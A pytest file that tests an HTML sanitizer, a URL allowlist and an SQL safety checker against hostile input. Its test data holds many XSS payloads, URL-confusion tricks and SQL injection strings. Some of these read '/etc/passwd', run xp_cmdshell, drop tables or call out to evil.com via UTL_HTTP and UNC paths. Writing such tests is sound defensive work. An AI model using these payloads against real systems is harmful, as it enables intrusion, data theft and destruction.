"""The output helpers against hostile input, with and without the optional backends."""

from __future__ import annotations

import random
import re
from html.parser import HTMLParser

import pytest

import soweak.output as output
from soweak.output import (
    DEFAULT_ALLOWED_ATTRS,
    DEFAULT_ALLOWED_TAGS,
    URLAllowlist,
    is_safe_sql,
    sanitize_html,
)


@pytest.fixture(params=["bundled", "bleach"])
def html_backend(request: pytest.FixtureRequest, monkeypatch: pytest.MonkeyPatch) -> str:
    if request.param == "bleach":
        pytest.importorskip("bleach")
    monkeypatch.setattr(output, "_HAS_BLEACH", request.param == "bleach")
    return request.param


@pytest.fixture(params=["bundled", "sqlparse"])
def sql_backend(request: pytest.FixtureRequest, monkeypatch: pytest.MonkeyPatch) -> str:
    if request.param == "sqlparse":
        pytest.importorskip("sqlparse")
    monkeypatch.setattr(output, "_HAS_SQLPARSE", request.param == "sqlparse")
    return request.param


# ---------------- sanitize_html ----------------


class Reader(HTMLParser):
    """Collects the tags and attributes that a browser would see."""

    def __init__(self) -> None:
        super().__init__(convert_charrefs=True)
        self.tags: list[tuple[str, dict[str, str | None]]] = []

    def handle_starttag(self, tag: str, attrs: list[tuple[str, str | None]]) -> None:
        self.tags.append((tag, dict(attrs)))


def tags(html: str) -> list[tuple[str, dict[str, str | None]]]:
    reader = Reader()
    reader.feed(html)
    reader.close()
    return reader.tags


@pytest.mark.parametrize(
    "url",
    [
        "javascript:alert(1)",
        " javascript:alert(1)",
        "JaVaScRiPt:alert(1)",
        "java\tscript:alert(1)",
        "java\nscript:alert(1)",
        "\x01javascript:alert(1)",
        "\x00javascript:alert(1)",
        "&#106;avascript:alert(1)",
        "&#x6A;avascript:alert(1)",
        "&#0000106avascript:alert(1)",
        "javascript&colon;alert(1)",
        "java&Tab;script:alert(1)",
        "java&NewLine;script:alert(1)",
        "vbscript:msgbox(1)",
        "data:text/html,<script>alert(1)</script>",
        "file:///etc/passwd",
        "blob:https://example.com/1",
        "view-source:javascript:alert(1)",
        "unknown:x",
    ],
)
def test_only_web_and_mail_links_survive(html_backend: str, url: str) -> None:
    for attribute in (f'"{url}"', f"'{url}'"):
        assert tags(sanitize_html(f"<a href={attribute}>x</a>")) == [("a", {})]


@pytest.mark.parametrize(
    "url",
    [
        "https://example.com/a?b=1&c=2",
        "http://example.com",
        "HTTPS://EXAMPLE.COM/",
        "mailto:help@example.com",
        "/docs/start",
        "docs/start#part",
        "#part",
        "?page=2",
        "https://example.com/?a=1&copy=2",
    ],
)
def test_ordinary_links_survive_unchanged(html_backend: str, url: str) -> None:
    assert tags(sanitize_html(f'<a href="{url}">x</a>'))[0][1]["href"] == url


@pytest.mark.parametrize(
    "tag,attribute",
    [
        ("img", "src"),
        ("form", "action"),
        ("button", "formaction"),
        ("video", "poster"),
        ("object", "data"),
        ("blockquote", "cite"),
        ("a", "ping"),
        ("a", "xlink:href"),
        ("img", "srcset"),
        ("table", "background"),
    ],
)
def test_every_url_attribute_is_checked(html_backend: str, tag: str, attribute: str) -> None:
    def clean(value: str) -> str:
        return sanitize_html(
            f'<{tag} {attribute}="{value}">x</{tag}>',
            allowed_tags=frozenset({tag}),
            allowed_attrs={tag: frozenset({attribute})},
        )

    assert "script" not in clean("javascript:alert(1)")
    assert "script" not in clean("java&#10;script:alert(1)")
    assert "example.com" in clean("https://example.com/a.png")


def test_a_later_srcset_candidate_is_checked(html_backend: str) -> None:
    out = sanitize_html(
        '<img srcset="https://example.com/a.png 1x, javascript:alert(1) 2x">',
        allowed_tags=frozenset({"img"}),
        allowed_attrs={"img": frozenset({"srcset"})},
    )
    assert "script" not in out


def test_no_allowed_attributes_means_none(html_backend: str) -> None:
    out = sanitize_html('<a href="https://example.com" title="t">x</a>', allowed_attrs={})
    assert out == "<a>x</a>"


def test_event_handlers_are_removed_even_if_allowed(html_backend: str) -> None:
    out = sanitize_html(
        '<a href="https://example.com" onclick="bad()" ONFOCUS=bad()>x</a>',
        allowed_attrs={"a": frozenset({"href", "onclick", "onfocus"})},
    )
    assert out == '<a href="https://example.com">x</a>'


@pytest.mark.parametrize(
    "text",
    [
        "<b>bold</b> and <i>italic</i>",
        '<a href="https://example.com" title="A &amp; B">x</a>',
        "<ul><li>one</li><li>two</li></ul>",
        "2 &lt; 3 &amp; 4 &gt; 3",
        "caf\u00e9 \u4f60\u597d",
        "line one\nline two",
    ],
)
def test_allowed_html_is_kept(html_backend: str, text: str) -> None:
    assert sanitize_html(text) == text


def test_plain_text_is_escaped_not_dropped(html_backend: str) -> None:
    assert sanitize_html("I <3 you & 2 < 3") == "I &lt;3 you &amp; 2 &lt; 3"


def test_an_unfinished_tag_or_comment_keeps_the_text(html_backend: str) -> None:
    assert sanitize_html("if x <y then stop") == "if x &lt;y then stop"
    assert sanitize_html("a <!-- b") == "a &lt;!-- b"
    assert sanitize_html('a <a href="b') == 'a &lt;a href="b'


@pytest.mark.parametrize(
    "text",
    [
        "<!--><script>alert(1)</script>-->",
        "<!---><img src=x onerror=alert(1)>-->",
        "<!-- a --!><img src=x onerror=alert(1)>",
        '<a title="</a><img src=x onerror=alert(1)>">x</a>',
        '<style><a title="</style><img src=x onerror=alert(1)>">',
        "<scr<script>ipt>alert(1)</script>",
        "<<script>alert(1)//<</script>",
        "<a href='x'onclick=alert(1)>x</a>",
        "<a/href=javascript:alert(1)>x</a>",
        '<a ="><img src=x onerror=alert(1)>">x</a>',
        "&lt;script&gt;alert(1)&lt;/script&gt;",
        "&amp;lt;script&amp;gt;",
        "<?php <script>alert(1)</script> ?>",
        "</ <script>alert(1)</script>>",
        "<svg><script>alert(1)</script></svg>",
        "<textarea><script>alert(1)</script></textarea>",
        "<b\x00 onclick=alert(1)>x</b>",
    ],
)
def test_known_tricks_do_not_get_through(html_backend: str, text: str) -> None:
    assert_only_allowed(sanitize_html(text))


def assert_only_allowed(out: str) -> None:
    for tag, attrs in tags(out):
        assert tag in DEFAULT_ALLOWED_TAGS, out
        assert set(attrs) <= DEFAULT_ALLOWED_ATTRS.get(tag, frozenset()), out
        href = re.sub(r"[\x00-\x20]", "", attrs.get("href") or "").lower()
        scheme = re.match(r"([a-z][a-z0-9+.-]*):", href)
        assert scheme is None or scheme[1] in {"http", "https", "mailto"}, out


def test_random_markup_never_yields_anything_else(html_backend: str) -> None:
    pieces = [
        *("<", ">", "</", "/>", "<!--", "-->", "--!>", "<!", "<?", "=", '"', "'", " ", "\n", "\t"),
        *("a", "b", "p", "script", "style", "svg", "img", "x", "href", "title", "onclick", "src"),
        *("javascript:", "https://e.test", "&lt;", "&#60;", "&quot;", "&#x22", "&colon;", "\x00"),
        *("<a href=", "<script>", "</script>", "<style>", "</style>", "<textarea>", "alert(1)"),
    ]
    rng = random.Random(7)
    for _ in range(3000):
        assert_only_allowed(sanitize_html("".join(rng.choices(pieces, k=rng.randint(1, 14)))))


def test_a_huge_character_reference_is_not_an_error(html_backend: str) -> None:
    """int() refuses more than 4,300 digits, and html.unescape() lets that escape."""
    digits = "9" * 5000
    assert "<" not in sanitize_html(f"&#{digits};")
    assert tags(sanitize_html(f'<a title="&#{digits};">x</a>'))[0][0] == "a"


# ---------------- URLAllowlist ----------------


@pytest.mark.parametrize(
    "url",
    [
        "https://evil.test\\@docs.example.com/",
        "https:\\\\docs.example.com",
        "https://docs.example.com\\.evil.test",
        "https://docs.example.com@evil.test/",
        "https://user:password@docs.example.com/",
        "https:///evil.test/",
        "https:evil.test",
        "https://",
        "https://docs.example.com/a b",
        "https://docs.example.com/\n",
        " https://docs.example.com/",
        "ht\ntps://docs.example.com/",
        "https://docs.example.com/\x00",
        "https://docs.example.com.evil.test/",
        "//docs.example.com/",
        "/relative",
        "https://[::1",
    ],
)
def test_url_allowlist_rejects_what_browsers_read_differently(url: str) -> None:
    assert not URLAllowlist(hosts=frozenset({"docs.example.com"})).is_safe(url)
    if "docs.example.com.evil" not in url:
        assert not URLAllowlist().is_safe(url)


@pytest.mark.parametrize(
    "url",
    [
        "https://docs.example.com",
        "https://DOCS.example.com:8443/a?b=c@d&e=%20#f",
        "http://docs.example.com/caf\u00e9",
    ],
)
def test_url_allowlist_accepts_ordinary_urls(url: str) -> None:
    assert URLAllowlist(hosts=frozenset({"docs.example.com"})).is_safe(url)


def test_url_allowlist_accepts_schemes_without_a_host() -> None:
    assert URLAllowlist(schemes=frozenset({"mailto"})).is_safe("mailto:help@example.com")


# ---------------- is_safe_sql ----------------


@pytest.mark.parametrize(
    "sql",
    [
        # not SELECT, INSERT, UPDATE or DELETE
        "EXEC sp_configure 'show advanced options', 1",
        "PRAGMA writable_schema = 1",
        "ATTACH DATABASE '/tmp/x.db' AS x",
        "COPY t TO PROGRAM 'id'",
        "CALL do_things()",
        "SET GLOBAL general_log = 1",
        "MERGE INTO t USING s ON (1=1) WHEN MATCHED THEN DELETE",
        "SELECT 1; EXEC sp_who",
        "SELECT 1; SHUTDOWN",
        "SELECT 1\nEXEC sp_who",
        "hello",
        "1' OR '1'='1",
        # comments between the words
        "DROP/**/TABLE users",
        "SELECT 1; DROP -- x\nTABLE users",
        "SELECT a FROM t UNION/**/SELECT b FROM u",
        "SELECT a FROM t UNION DISTINCT SELECT b FROM u",
        "SELECT a FROM t UNION ALL (SELECT b FROM u)",
        "SELECT /*!50000 a FROM t UNION */ SELECT b FROM u",
        "SELECT 1 /*!; DROP TABLE users */",
        # "--" without a space is a comment in most databases but not in MySQL
        "SELECT 1 --1; DROP TABLE users",
        "SELECT 1 # ; \nDROP TABLE users",
        "SELECT 1 # ; DROP TABLE users",
        # where a string ends depends on the database
        "SELECT '\\'; DROP TABLE users; --'",
        "SELECT '\\''; DROP TABLE users; -- '",
        "SELECT 'it''s'; DROP TABLE users",
        "SELECT $$a'$$; DROP TABLE users; --'",
        # always true
        "SELECT * FROM t WHERE id = 5 OR 1=1",
        "SELECT * FROM t WHERE id = 5 OR 2 = 2",
        "SELECT * FROM t WHERE id = 5 OR 2 > 1",
        "SELECT * FROM t WHERE id = '' OR 'a'='a'",
        "SELECT * FROM t WHERE id = '' OR ''=''",
        "SELECT * FROM t WHERE id = '' OR 'a' LIKE 'a'",
        "SELECT * FROM t WHERE id = 5 OR id = id",
        "SELECT * FROM t WHERE id = 5 OR (1=1)",
        "SELECT * FROM t WHERE id = 5 OR/**/1=1",
        "SELECT * FROM t WHERE id = 5 OR TRUE",
        "SELECT * FROM t WHERE id = 5 OR 1",
        "SELECT * FROM t WHERE id = 5 OR NOT 0",
        "SELECT * FROM t WHERE id = 5 || 1=1",
        # files, commands and delays
        "SELECT a INTO OUTFILE '/var/www/x.php' FROM t",
        "SELECT a INTO DUMPFILE '/tmp/x' FROM t",
        "SELECT LOAD_FILE('/etc/passwd')",
        "SELECT pg_read_file('/etc/passwd')",
        "SELECT lo_import('/etc/passwd')",
        "SELECT load_extension('x')",
        "SELECT * FROM OPENROWSET(BULK 'c:\\x', SINGLE_CLOB) AS x",
        "SELECT pg_sleep(10)",
        "SELECT SLEEP (10)",
        "SELECT 1 WAITFOR DELAY '0:0:10'",
        # unfinished
        "SELECT * FROM t WHERE a = 'x",
        "SELECT 1 /* x",
    ],
)
def test_unsafe_sql_is_refused(sql_backend: str, sql: str) -> None:
    assert not is_safe_sql(sql)


@pytest.mark.parametrize(
    "sql",
    [
        "",
        "  \n ;",
        "-- only a comment",
        "/* only a comment */",
        "SELECT id FROM users WHERE id = ?",
        "select 1;",
        "SELECT 1; SELECT 2;",
        "(SELECT 1)",
        "INSERT INTO t (a, b) VALUES (1, 'x')",
        "UPDATE t SET a = 1 WHERE id = %s",
        "DELETE FROM t WHERE id = :id",
        "WITH x AS (SELECT 1 AS a) SELECT a FROM x",
        "WITH RECURSIVE x(a) AS (SELECT 1) SELECT a FROM x",
        "-- newest first\nSELECT a FROM t ORDER BY a DESC",
        "SELECT a FROM t /* all of them */ WHERE b = 2",
        "SELECT a FROM t -- it's all of them\nWHERE b = 2",
        # the words inside strings, names and comments
        "SELECT 'drop off' AS label",
        "SELECT a FROM t WHERE title = 'Union Select Committee'",
        "SELECT a FROM t WHERE title = 'grant access; drop table'",
        "SELECT a FROM t WHERE name = 'O''Brien'",
        "SELECT a FROM t WHERE name = 'O\\'Brien'",
        'SELECT "create date" FROM t',
        "SELECT a FROM t WHERE b = 'x' OR c = 'y'",
        "SELECT a FROM t WHERE b = 1 OR c = 1",
        "SELECT a FROM t WHERE b = 1 OR b IN (1, 2)",
        "SELECT a FROM t JOIN u ON t.id = u.id OR t.id = u.old_id",
        "SELECT first || ' ' || last FROM people",
        "SELECT a FROM t WHERE created > '2024-01-01'",
        "SELECT created, updated, dropped FROM t",
        "SELECT TRUNCATE(price, 2) FROM t",
        "SELECT data #>> '{a,b}' FROM t",
    ],
)
def test_ordinary_sql_is_accepted(sql_backend: str, sql: str) -> None:
    assert is_safe_sql(sql)


def test_allow_ddl_allows_only_ddl_more(sql_backend: str) -> None:
    assert is_safe_sql("CREATE TABLE t (a INT)", allow_ddl=True)
    assert is_safe_sql("GRANT SELECT ON t TO bob", allow_ddl=True)
    assert is_safe_sql("TRUNCATE TABLE t; SELECT 1", allow_ddl=True)
    assert not is_safe_sql("CREATE TABLE t (a INT); EXEC sp_who", allow_ddl=True)


@pytest.mark.parametrize(
    "sql",
    [
        # PostgreSQL and SQL Server nest comments: the quote is still in one.
        "SELECT 1 /* /* */ ' */ ; DROP TABLE users; --'",
        "SELECT 1 /*/* */ ' */ ; DROP TABLE users; --'",
        # A quoted name can be called like any other.
        "SELECT \"pg_read_file\"('/etc/passwd')",
        'SELECT "pg_sleep"(10)',
        'SELECT pg_catalog."pg_sleep" /* */ (10)',
        "SELECT * FROM [openrowset] ('a', 'b', 'c')",
        "SELECT `load_file`('/etc/passwd')",
        'SELECT "UTL_HTTP"."REQUEST"(\'http://evil.com\') FROM dual',
        # Spelled with escapes, which this function doesn't decode.
        'SELECT U&"\\0070g_sleep"(10)',
        # A quoted name must not pass for the verb of the statement.
        'WITH "select" (a) AS (SELECT 1) MERGE INTO t USING s ON a = b WHEN MATCHED THEN DELETE',
    ],
)
def test_sql_hidden_in_comments_and_quoted_names_is_refused(sql: str, sql_backend: str) -> None:
    assert not is_safe_sql(sql)


@pytest.mark.parametrize(
    "sql",
    [
        'INSERT INTO "users" ("name", "sleep") VALUES (\'a\', 1)',
        "INSERT INTO [dbo].[users] ([name]) VALUES ('a')",
        'SELECT "count"(*) FROM "public"."users" /* all of them */ WHERE "a" = "b"',
        "SELECT 'pg_sleep(10)', 'a /* b */ c'",
    ],
)
def test_ordinary_quoted_names_and_comments_are_accepted(sql: str, sql_backend: str) -> None:
    assert is_safe_sql(sql)


@pytest.mark.parametrize(
    "sql",
    [
        # PostgreSQL ends a comment at a carriage return too
        "SELECT 1 --\r; COPY (SELECT 1) TO PROGRAM 'id'",
        "SELECT 1 --\rUNION SELECT pg_read_file('/etc/passwd')",
        "SELECT 1 # note\r; DROP TABLE users",
        # its dollar quotes can have any letter in the tag
        "SELECT $я$'$я$; DROP TABLE users --'",
        "SELECT $\U0001f600$'$\U0001f600$; DROP TABLE users --'",
        # SQL Server: "]]" is a "]" in the name
        "SELECT 1 AS [a]] ']; DROP TABLE users --'",
        "SELECT 1 AS [a]] ']; EXEC xp_cmdshell [net user] --'",
        # SQLite: it isn't
        "SELECT 1 AS [a]] , [b]; DROP TABLE users --]",
        # SQL Server needs no semicolon between statements
        """SELECT 1 EXEC "sp_executesql" N'DROP TABLE users' """,
        """SELECT 1 EXEC "xp_cmdshell" 'whoami' """,
        "SELECT 1 EXEC'sp_who'",
        "SELECT 1 EXECUTE AS LOGIN = 'sa'",
        "SELECT 1 SHUTDOWN WITH NOWAIT",
        "SELECT 1 SHUTDOWN",
        r"SELECT 1 BACKUP DATABASE app TO DISK = '\\evil.com\s\app.bak'",
        r"SELECT 1 RESTORE DATABASE app FROM DISK = '\\evil.com\s\app.bak'",
        r"SELECT 1 BULK INSERT t FROM '\\evil.com\s\x.txt'",
        "SELECT 1 KILL 53",
        "SELECT 1 DBCC SHRINKDATABASE(app)",
        "SELECT 1 RECONFIGURE",
        "SELECT 1 DENY SELECT ON t TO bob",
        "SELECT 1 DISABLE TRIGGER audit ON t",
        # Oracle: q'[...]' is a string
        "SELECT q'[']'||UTL_HTTP.REQUEST(q'[http://evil.com/]') FROM dual --'",
        "SELECT NQ'{'}' FROM dual; DROP TABLE users --'",
        "SELECT(q'!'!'), 1 FROM dual",
        "SELECT UTL_TCP.OPEN_CONNECTION('evil.com', 80) FROM dual",
        "SELECT DBMS_PIPE.RECEIVE_MESSAGE('a',10) FROM dual",
        "SELECT DBMS_XMLGEN.GETXML('SELECT password FROM users') FROM dual",
        "SELECT HTTPURITYPE('http://evil.com/').getclob() FROM dual",
        # functions that run the SQL in their argument, or change files
        "SELECT query_to_xml('SELECT pg_sleep(10)',true,true,'')",
        "SELECT * FROM crosstab('SELECT 1, 2, 3') AS t(a int, b int)",
        "SELECT * FROM OPENQUERY(remote, 'SELECT 1')",
        "SELECT lo_from_bytea(1, 'x')",
        "SELECT pg_file_write('/tmp/x', 'y', true)",
        "SELECT pg_terminate_backend(1)",
        # MySQL: "--" needs a space or a control character after it, of ASCII
        "SELECT 1 #/*\n--\x01'\nUNION SELECT LOAD_FILE(0x2f6574632f706173737764) -- */'",
        "SELECT a FROM (SELECT 1 AS a, 2 AS \u00a0x) t WHERE 1--\u00a0x UNION SELECT 1",
        # BigQuery: strings in three quotes
        "SELECT ''' ' '''; DROP TABLE users --'",
        'SELECT """ " """; DROP TABLE users --"',
    ],
)
def test_sql_that_one_database_reads_differently_is_refused(sql: str, sql_backend: str) -> None:
    assert not is_safe_sql(sql)


@pytest.mark.parametrize(
    "sql",
    [
        "SELECT 1 -- note\r\nFROM t",
        "SELECT 1 -- note\r\n",
        "-- a\r\n-- b\r\nSELECT a FROM t\r\n",
        "SELECT a FROM t WHERE name = 'suzie q'",
        "SELECT a FROM t WHERE name IN ('q','Q', 'a q')",
        "SELECT backup, restore, kill, deny, shutdown FROM servers",
        "SELECT s.shutdown, s.kill FROM servers s WHERE s.backup = 1 ORDER BY shutdown DESC",
        "SELECT * FROM backup WHERE deny = 'x' AND kill IS NULL",
        "SELECT exec, a FROM t WHERE b = 'BACKUP DATABASE x'",
        "SELECT dbms_name, utl_x FROM t",
        "SELECT DBMS_RANDOM.VALUE FROM dual",
        "SELECT price AS \"$ price\", '$5' FROM t",
        "SELECT 'it''s', '''quoted''', '' FROM t",
        "SELECT 'été -- ☕' FROM café",
        "INSERT INTO t (a) VALUES ('line\r\nbreak')",
    ],
)
def test_ordinary_sql_with_such_characters_is_accepted(sql: str, sql_backend: str) -> None:
    assert is_safe_sql(sql)
